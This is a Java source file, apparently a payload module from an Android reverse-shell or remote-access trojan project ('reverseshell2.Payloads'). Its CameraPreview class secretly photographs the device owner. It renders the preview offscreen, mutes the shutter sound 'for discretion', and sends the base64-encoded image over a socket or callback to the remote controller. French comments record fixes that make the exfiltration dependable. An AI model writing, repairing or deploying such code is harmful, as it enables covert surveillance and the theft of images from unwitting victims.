package com.example.reverseshell2.Payloads;

import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.SurfaceTexture;
import android.hardware.Camera;
import android.util.Log;

import android.util.Base64;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.OutputStream;

import java.util.List;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;


public class CameraPreview {
    private Camera camera;
    private Context context;
    private OutputStream out;
    private PhotoCallback callback;
    static String TAG = "cameraPreviewClass";

    private final Object stateLock = new Object();
    private boolean capturing = false;

    // [FIX] decodage/compression/base64 + callback hors du thread UI (le callback
    // Camera.onPictureTaken arrive sur le main looper : ecrire sur la socket la-bas
    // declenchait NetworkOnMainThreadException et la photo n'etait jamais envoyee).
    private static final ExecutorService PHOTO_EXECUTOR =
            Executors.newSingleThreadExecutor(r -> {
                Thread t = new Thread(r, "photo-worker");
                t.setDaemon(true);
                return t;
            });

    /** [FIX] callback utilise par le mode multi-client pour envoyer l'image via frame JSON. */
    public interface PhotoCallback {
        void onPhoto(String base64Image);
    }

    public CameraPreview(Context context) {
        this.context = context;
    }

    /** Mode legacy (tcpConnection) : ecrit l'image base64 + END123 sur le flux fourni. */
    public void startUp(int cameraID, OutputStream outputStream) {
        synchronized (stateLock) {
            if (capturing) {
                return;
            }
            this.callback = null;
            this.out = outputStream;
            this.capturing = true;
        }
        startUpInternal(cameraID);
    }

    /** Mode multi-client : renvoie l'image base64 via callback, sans ecrire sur la socket. */
    public void startUpWithCallback(int cameraID, PhotoCallback callback) {
        synchronized (stateLock) {
            if (capturing) {
                if (callback != null) callback.onPhoto(null);
                return;
            }
            this.callback = callback;
            this.out = null;
            this.capturing = true;
        }
        startUpInternal(cameraID);
    }

    private void startUpInternal(int cameraID) {
        Camera cam;
        try {
            cam = Camera.open(cameraID);
        } catch (Throwable e) {
            Log.e(TAG, "Camera.open(" + cameraID + ") impossible", e);
            notifyFailure();
            return;
        }
        if (cam == null) {
            notifyFailure();
            return;
        }
        synchronized (stateLock) {
            camera = cam;
        }
        try {
            Camera.Parameters parameters = cam.getParameters();
            List<Camera.Size> allSizes = parameters.getSupportedPictureSizes();
            if (allSizes != null && !allSizes.isEmpty()) {
                Camera.Size size = allSizes.get(0);
                for (int i = 0; i < allSizes.size(); i++) {
                    if (allSizes.get(i).width > size.width) {
                        size = allSizes.get(i);
                    }
                }
                parameters.setPictureSize(size.width, size.height);
                cam.setParameters(parameters);
            }
            cam.setPreviewTexture(new SurfaceTexture(0));
            cam.startPreview();
            // [FIX] discretion : coupe le son d'obturateur quand le systeme le permet
            // (ignorer si le constructeur force le son, ex. camera.sound.forced=1).
            try {
                cam.enableShutterSound(false);
            } catch (Throwable ignored) {
            }
            cam.takePicture(null, null, new Camera.PictureCallback() {
                @Override
                public void onPictureTaken(byte[] data, Camera camera) {
                    releaseCamera();
                    sendPhoto(data);
                }
            });
        } catch (Throwable e) {
            Log.e(TAG, "startUpInternal error", e);
            notifyFailure();
        }
    }

    private void notifyFailure() {
        PhotoCallback cb;
        OutputStream o;
        Camera cam;
        synchronized (stateLock) {
            cb = callback;
            o = out;
            cam = camera;
            callback = null;
            out = null;
            camera = null;
            capturing = false;
        }
        if (cam != null) {
            try {
                cam.release();
            } catch (Exception ignored) {
            }
        }
        if (cb != null) {
            cb.onPhoto(null);
            return;
        }
        if (o != null) {
            try {
                o.write("END123\n".getBytes("UTF-8"));
                o.flush();
            } catch (IOException ex) {
                ex.printStackTrace();
            }
        }
    }

    private void sendPhoto(final byte[] data) {
        if (data == null || data.length == 0) {
            notifyFailure();
            return;
        }
        PHOTO_EXECUTOR.submit(new Runnable() {
            @Override
            public void run() {
                try {
                    Bitmap bitmap = BitmapFactory.decodeByteArray(data, 0, data.length);
                    if (bitmap == null) {
                        notifyFailure();
                        return;
                    }
                    ByteArrayOutputStream bos = new ByteArrayOutputStream();
                    bitmap.compress(Bitmap.CompressFormat.JPEG, 80, bos);
                    bitmap.recycle();
                    String encodedImage = Base64.encodeToString(bos.toByteArray(), Base64.NO_WRAP);

                    PhotoCallback cb;
                    OutputStream o;
                    synchronized (stateLock) {
                        cb = callback;
                        o = out;
                        callback = null;
                        out = null;
                        capturing = false;
                    }
                    if (cb != null) {
                        cb.onPhoto(encodedImage);
                        return;
                    }
                    if (o != null) {
                        o.write(encodedImage.getBytes("UTF-8"));
                        o.write("END123\n".getBytes("UTF-8"));
                        o.flush();
                    }
                } catch (Throwable e) {
                    Log.e(TAG, "sendPhoto error", e);
                    notifyFailure();
                }
            }
        });
    }

    private void releaseCamera() {
        Camera cam;
        synchronized (stateLock) {
            cam = camera;
            camera = null;
        }
        if (cam != null) {
            try {
                cam.stopPreview();
            } catch (Exception ignored) {
            }
            try {
                cam.release();
            } catch (Exception ignored) {
            }
        }
    }
}
